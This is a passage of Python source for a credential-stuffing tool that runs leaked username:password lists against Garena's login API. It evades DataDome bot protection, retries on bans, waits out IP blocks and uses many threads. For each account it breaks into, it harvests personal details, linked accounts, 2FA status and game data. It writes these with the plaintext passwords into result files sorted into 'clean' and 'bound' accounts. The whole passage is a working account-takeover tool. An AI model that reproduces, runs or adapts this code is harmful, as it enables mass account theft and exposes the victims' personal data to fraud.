    output += f"  {Colors.WHITE}↳ Email            : {Colors.WHITE}{details['email']} ({email_ver})\n"
    output += f"  {Colors.WHITE}↳ FB Username      : {Colors.GREEN}{details['security']['facebook_account'] or 'N/A'}\n"
    output += f"{line_color}╚════════════════════════════════════════════╝{colorama.Style.RESET_ALL}\n"
    
    output += f"{line_color}╔═══════════════GAME INFORMATION═════════════╗{colorama.Style.RESET_ALL}\n"
    for game in game_info:
        output += f"  {Colors.WHITE}↳ {game}\n"
    
    if codm_info and codm_nickname != 'N/A':
        output += f"  {Colors.WHITE}↳ CODM Nickname    : {Colors.BLUE}{codm_nickname}\n"
        output += f"  {Colors.WHITE}↳ CODM Level       : {Colors.BLUE}{codm_level}\n"
        output += f"  {Colors.WHITE}↳ CODM UID         : {Colors.BLUE}{codm_info.get('uid', 'N/A')}\n"
    
    output += f"{line_color}╚════════════════════════════════════════════╝{colorama.Style.RESET_ALL}\n"
    
    output += f"{line_color}╔═══════════════SECURITY STATUS═════════════╗{colorama.Style.RESET_ALL}\n"
    output += f"  {Colors.WHITE}↳ Mobile Bound     : {mobile_bound}\n"
    output += f"  {Colors.WHITE}↳ Email Verified   : {email_ver}\n"
    output += f"  {Colors.WHITE}↳ Facebook Linked  : {fb_linked}\n"
    output += f"  {Colors.WHITE}↳ Authenticator    : {authenticator_enabled}\n"
    output += f"  {Colors.WHITE}↳ 2FA Enabled      : {two_step_enabled}\n"
    output += f"  {Colors.WHITE}↳ Account Status   : {clean_status}\n"
    output += f"{line_color}╚═══════════════════════════════════════════╝{colorama.Style.RESET_ALL}\n"
    
    output += f"{Colors.LIGHTBLACK_EX}@ArchangelCrowley • {current_date}{colorama.Style.RESET_ALL}\n"
    
    plain_output = f"""
[✔] Login Successful

[ACCOUNT INFO]
• Username: {username}:{password}
• Last Login: {last_login_date}
• Location: {last_login_where}
• IP Address: {ipk}
• Login Country: {ipc}
• User Country: {details['personal']['country']}

[ACCOUNT DETAILS]
• Garena Shells: {details['profile']['shell_balance']}
• Avatar URL: {safe_avatar}
• Mobile No: {details['personal']['mobile_no']}
• Email: {details['email']} ({'Verified' if details['email_verified'] else 'Not Verified'})
• Facebook Username: {details['security']['facebook_account'] or 'N/A'}

[GAME INFO]
{chr(10).join(game_info) if game_info else 'No game connections found'}
{'' if not codm_info or codm_nickname == 'N/A' else f'''CODM: {codm_nickname} 🎮
CODM Level: {codm_level}
CODM UID: {codm_info.get('uid', 'N/A')}'''}

[SECURITY STATUS]
• Mobile Bound: {'Yes' if details['personal']['mobile_no'] != 'N/A' else 'No'}
• Email Verified: {'Verified' if details['email_verified'] else 'Not Verified'}
• Facebook Linked: {'Yes' if details['security']['facebook_connected'] else 'No'}
• Authenticator: {'Enabled' if details['security']['authenticator_app'] else 'Disabled'}
• 2FA Enabled: {'Enabled' if details['security']['two_step_verify'] else 'Disabled'}
• Account Status: {'Clean' if details['is_clean'] else 'Bound'}

---------------------[ NEXT ]---------------------

""".strip()

    os.makedirs("results", exist_ok=True)

    current_date_file = datetime.now().strftime("%Y%m%d")
    output_file = os.path.join("results", f"{'clean' if details['is_clean'] else 'notclean'}_{current_date_file}.txt")
    
    def strip_ansi_codes(text):
        import re
        ansi_escape = re.compile(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])')
        return ansi_escape.sub('', text)
    
    with open(output_file, "a", encoding="utf-8") as f:
        f.write(strip_ansi_codes(plain_output) + "\n\n")

    return output
   
def processaccount(session, account, password, cookie_manager, stats_tracker, max_retries=3):
    for attempt in range(max_retries):
        try:
            if attempt == 0:
                logger.info(f"🔁 Processing {account}")
            
            datadome = get_datadome_cookie(session)
            if not datadome:
                if attempt < max_retries - 1:
                    print(f"\r{Colors.YELLOW}🔄 Retrying DataDome for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                    time.sleep(10)
                    continue
                stats_tracker.update_invalid()
                return f"❌ {account}: DataDome cookie generation failed"
            session.cookies.set('datadome', datadome)
            
            v1, v2, new_datadome = prelogin(session, account)
            if not v1 or not v2:
                if attempt < max_retries - 1:
                    time.sleep(3)
                    continue
                stats_tracker.update_invalid()
                return f"❌ {account}: Invalid (Prelogin failed)"
            if new_datadome:
                session.cookies.set('datadome', new_datadome)
            
            sso_key = login(session, account, password, v1, v2)
            if not sso_key:
                if attempt < max_retries - 1:
                    time.sleep(3)
                    continue
                stats_tracker.update_invalid()
                return f"❌ {account}: Invalid (Login failed)"
            session.cookies.set('sso_key', sso_key)
            
            headers = {
                'accept': '*/*',
                'cookie': f'sso_key={sso_key}',
                'referer': 'https://account.garena.com/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'
            }
            
            init_url = "https://account.garena.com/api/account/init"
            init_response = session.get(init_url, headers=headers)
            
            if init_response.status_code == 403:
                if attempt < max_retries - 1:
                    retry_delay = 10 * (attempt + 1)
                    print(f"\r{Colors.YELLOW}🔄 Retrying 403 Forbidden for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                    time.sleep(retry_delay)
                    session.cookies.clear()
                    continue
                else:
                    stats_tracker.update_invalid()
                    return f"❌ {account}: Banned (403 Forbidden after {max_retries} attempts)"
            
            if init_response.status_code == 403 or 'banned' in init_response.text.lower():
                if attempt < max_retries - 1:
                    print(f"\r{Colors.YELLOW}🔄 Retrying banned account check for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
                    time.sleep(15)
                    continue
                
                current_cookie = get_fresh_cookie(session)
                if current_cookie:
                    cookie_manager.mark_banned(current_cookie)
                stats_tracker.update_invalid()
                return f"❌ {account}: Banned (Cookie flagged)"
                
            account_data = init_response.json()
            
            if 'error' in account_data:
                if account_data.get('error') == 'error_auth':
                    stats_tracker.update_invalid()
                    return f"⚠️ {account}: Invalid (Authentication error)"
                stats_tracker.update_invalid()
                return f"⚠️ {account}: Error fetching details ({account_data['error']})"
            
            if 'user_info' in account_data:
                details = parse_account_details(account_data)
            else:
                details = parse_account_details({'user_info': account_data})
            
            details['login_history'] = account_data.get("login_history", [])
            
            has_codm, codm_info = get_codm_info(session, account)
            details['has_codm'] = has_codm
            details['codm_info'] = codm_info
            
            game_info = get_game_connections(session, account)
            details['game_info'] = game_info
            
            os.makedirs("results", exist_ok=True)
            with open('results/account_details.json', 'a', encoding='utf-8') as f:
                json.dump({
                    'account': f"{account}:{password}",
                    'details': details,
                    'timestamp': time.time()
                }, f, ensure_ascii=False)
                f.write('\n')
            
            result = format_success_output(account, password, details, codm_info, game_info)
            
            os.makedirs("results", exist_ok=True)
            filename = 'results/clean_accounts.txt' if details['is_clean'] else 'results/bound_accounts.txt'
            with open(filename, 'a', encoding='utf-8') as f:
                f.write(result + '\n')
            
            current_cookie = get_fresh_cookie(session)
            if current_cookie:
                cookie_manager.save_cookie(current_cookie)
            
            stats_tracker.update_valid(details['is_clean'], has_codm)
            
            return result
            
        except Exception as e:
            if attempt == 0:
                logger.error(f"❌ Error processing {account}")
            print(f"\r{Colors.YELLOW}🔄 Retrying error for {account} ({attempt + 1}/{max_retries})", end='', flush=True)
            if attempt < max_retries - 1:
                time.sleep(3)
                continue
            stats_tracker.update_invalid()
            return f"❌ {account}: Error ({str(e)})"
    
    stats_tracker.update_invalid()
    return f"❌ {account}: Max retries exceeded"

def get_fresh_cookie(session):
    try:
        cookies = session.cookies.get_dict()
        cookie_parts = []
        if 'sso_key' in cookies and cookies['sso_key']:
            cookie_parts.append(f"sso_key={cookies['sso_key']}")
        if 'datadome' in cookies and cookies['datadome']:
            cookie_parts.append(f"datadome={cookies['datadome']}")
        
        if cookie_parts:
            return "; ".join(cookie_parts)
    except Exception:
        pass
    return None

def get_combo_files():
    combo_folder = "combo"
    if not os.path.exists(combo_folder):
        os.makedirs(combo_folder)
        logger.info(f"📁 Created '{combo_folder}' folder. Please add your combo files there.")
        return []
    
    txt_files = [f for f in os.listdir(combo_folder) if f.endswith('.txt')]
    return txt_files

def select_combo_file():
    txt_files = get_combo_files()
    
    if not txt_files:
        logger.error("❌ No combo files found in 'combo' folder!")
        logger.info("💡 Please add your combo files (txt format) to the 'combo' folder.")
        return None
    
    print(f"\n{Colors.CYAN}╔══════════════════════════════════════════════════════════════╗")
    print(f"║                   SELECT COMBO FILE                         ║")
    print(f"╚══════════════════════════════════════════════════════════════╝{Colors.RESET}")
    
    for i, file in enumerate(txt_files, 1):
        file_path = os.path.join("combo", file)
        file_size = os.path.getsize(file_path)
        line_count = sum(1 for _ in open(file_path, 'r', encoding='utf-8', errors='ignore'))
        print(f"   {Colors.WHITE}[{i}] {file} ({line_count} lines, {file_size} bytes){Colors.RESET}")
    
    while True:
        try:
            choice = int(input(f"\n{Colors.GREEN}Select a file (1-{len(txt_files)}): {Colors.RESET}"))
            if 1 <= choice <= len(txt_files):
                selected_file = os.path.join("combo", txt_files[choice-1])
                logger.info(f"✅ Selected: {txt_files[choice-1]}")
                return selected_file
            else:
                print(f"{Colors.RED}Invalid choice! Please select between 1-{len(txt_files)}{Colors.RESET}")
        except ValueError:
            print(f"{Colors.RED}Please enter a valid number!{Colors.RESET}")

def select_threads():
    print(f"\n{Colors.CYAN}╔══════════════════════════════════════════════════════════════╗")
    print(f"║                   SELECT THREAD COUNT                       ║")
    print(f"╚══════════════════════════════════════════════════════════════╝{Colors.RESET}")
    
    while True:
        try:
            num_threads = int(input(f"{Colors.GREEN}Enter the number of threads to use: {Colors.RESET}"))
            if num_threads <= 0:
                print(f"{Colors.RED}Please enter a positive number for threads.{Colors.RESET}")
            else:
                return num_threads
        except ValueError:
            print(f"{Colors.RED}Invalid input! Please enter a valid number.{Colors.RESET}")

def main():
    print_banner()
    
    os.makedirs("combo", exist_ok=True)
    os.makedirs("results", exist_ok=True)
    
    # Initialize IP Manager
    ip_manager = IPManager()
    logger.info(f"{Colors.CYAN}🌐 Current IP: {ip_manager.current_ip}{Colors.RESET}")
    
    cookie_manager = CookieManager()
    stats_tracker = StatsTracker()
    
    valid_cookie = cookie_manager.get_valid_cookie()
    if valid_cookie:
        logger.info(f"✅ Loaded valid cookie from storage")
    
    num_threads = select_threads()
    combo_file = select_combo_file()
    
    if not combo_file:
        return
    
    if not os.path.exists(combo_file):
        logger.error(f"❌ Combo file '{combo_file}' not found!")
        return
    
    with open(combo_file, 'r', encoding='utf-8', errors='ignore') as f:
        combos = [line.strip() for line in f if ':' in line and line.strip()]
    
    if not combos:
        logger.error("❌ No valid combos found in the file!")
        return
    
    logger.info(f"✅ Loaded {len(combos)} accounts to check")
    
    results = []
    lock = Lock()
    processed_count = 0
    ip_block_detected = False
    
    def process_combo(combo):
        nonlocal processed_count, ip_block_detected
        
        # Check if IP block was detected by another thread
        if ip_block_detected:
            return
        
        try:
            account, password = combo.split(':', 1)
        except ValueError:
            logger.error(f"❌ Invalid combo format: {combo}")
            return
        
        session = requests.Session()
        session.verify = False
        requests.packages.urllib3.disable_warnings()
        
        if valid_cookie:
            applyck(session, valid_cookie)
        
        result = processaccount(session, account, password, cookie_manager, stats_tracker, max_retries=3)
        
        with lock:
            # Check if IP block was detected during processing
            if "403 Forbidden" in result and "Max retries reached" in result:
                ip_block_detected = True
                logger.error(f"{Colors.RED}🚫 IP BLOCK DETECTED!{Colors.RESET}")
                return
            
            results.append(result)
            processed_count += 1
            
            print(f"\n{Colors.CYAN}{'='*80}{Colors.RESET}")
            print(f"{Colors.YELLOW}{stats_tracker.display_stats()}{Colors.RESET}")
            print(f"{Colors.CYAN}{'='*80}{Colors.RESET}")
            
            if "[✔ LOGIN SUCCESSFUL]" in result:
                print(result)
            else:
                logger.info(result)
            
            progress = (processed_count / len(combos)) * 100
            logger.info(f"📊 Progress: {processed_count}/{len(combos)} ({progress:.1f}%)")
        
        session.close()
    
    logger.info(f"\n{Colors.LIGHTGREEN_EX}🚀 Starting account checking process...{Colors.RESET}")
    logger.info(f"{Colors.CYAN}📁 Results will be saved in 'results' folder{Colors.RESET}")
    
    # Process accounts with IP block detection
    remaining_combos = combos.copy()
    
    while remaining_combos and not ip_block_detected:
        batch_size = min(num_threads * 2, len(remaining_combos))
        batch = remaining_combos[:batch_size]
        
        with ThreadPoolExecutor(max_workers=num_threads) as executor:
            list(executor.map(process_combo, batch))
        
        # Remove processed combos
        remaining_combos = remaining_combos[batch_size:]
        
        # Check if IP block was detected
        if ip_block_detected:
            logger.error(f"{Colors.RED}🚫 IP BLOCK DETECTED!{Colors.RESET}")
            logger.info(f"{Colors.YELLOW}Current IP: {ip_manager.current_ip}{Colors.RESET}")
            logger.info(f"{Colors.YELLOW}Waiting for IP to change...{Colors.RESET}")
            
            # Wait for IP change
            if ip_manager.wait_for_ip_change():
                ip_block_detected = False
                logger.info(f"{Colors.GREEN}🔄 Resuming with remaining {len(remaining_combos)} accounts...{Colors.RESET}")
            else:
                logger.error(f"{Colors.RED}❌ Failed to detect IP change. Exiting.{Colors.RESET}")
                break
    
    if not ip_block_detected:
        time.sleep(2)
        
        print(f"\n{Colors.CYAN}{'='*80}{Colors.RESET}")
        print(f"{Colors.LIGHTGREEN_EX}🎯 CHECKING COMPLETE - FINAL SUMMARY{Colors.RESET}")
        print(f"{Colors.CYAN}{'='*80}{Colors.RESET}")
        
        final_stats = stats_tracker.get_stats()
        
        print(f"\n{Colors.WHITE}📊 FINAL RESULTS SUMMARY:{Colors.RESET}")
        print(f"{Colors.CYAN}┌{'─'*30}┬{'─'*15}┬{'─'*15}┐{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.WHITE}{'STATUS':<28}{Colors.CYAN} │ {Colors.WHITE}{'COUNT':<13}{Colors.CYAN} │ {Colors.WHITE}{'PERCENTAGE':<13}{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}├{'─'*30}┼{'─'*15}┼{'─'*15}┤{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.GREEN}✅ VALID ACCOUNTS{'':<11}{Colors.CYAN} │ {Colors.WHITE}{final_stats['valid']:<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['valid']/len(combos)*100:>13.1f}%{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.YELLOW}⚠️  WARNING/ERRORS{'':<11}{Colors.CYAN} │ {Colors.WHITE}{final_stats['invalid']:<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['invalid']/len(combos)*100:>13.1f}%{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.GREEN}✨ CLEAN ACCOUNTS{'':<12}{Colors.CYAN} │ {Colors.WHITE}{final_stats['clean']:<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['clean']/len(combos)*100:>13.1f}%{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.YELLOW}🔗 BOUND ACCOUNTS{'':<12}{Colors.CYAN} │ {Colors.WHITE}{final_stats['not_clean']:<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['not_clean']/len(combos)*100:>13.1f}%{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.BLUE}🎮 CODM ACCOUNTS{'':<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['codm']:<13}{Colors.CYAN} │ {Colors.WHITE}{final_stats['codm']/len(combos)*100:>13.1f}%{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}└{'─'*30}┴{'─'*15}┴{'─'*15}┘{Colors.RESET}")
        print(f"{Colors.CYAN}│ {Colors.WHITE}{'TOTAL ACCOUNTS':<28}{Colors.CYAN} │ {Colors.WHITE}{len(combos):<13}{Colors.CYAN} │ {Colors.WHITE}{'100.0%':>13}{Colors.CYAN} │{Colors.RESET}")
        print(f"{Colors.CYAN}└{'─'*30}┴{'─'*15}┴{'─'*15}┘{Colors.RESET}")
        
        logger.info(f"\n{Colors.LIGHTGREEN_EX}📁 Results saved in 'results' folder:{Colors.RESET}")
        logger.info(f"   {Colors.WHITE}• clean_accounts.txt{Colors.RESET}")
        logger.info(f"   {Colors.WHITE}• bound_accounts.txt{Colors.RESET}")
        logger.info(f"   {Colors.WHITE}• account_details.json{Colors.RESET}")
        logger.info(f"   {Colors.WHITE}• [date]_clean.txt / [date]_notclean.txt{Colors.RESET}")
        
        logger.info(f"\n{Colors.LIGHTGREEN_EX}🎉 Checking completed at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{Colors.RESET}")

if __name__ == "__main__":
    main()
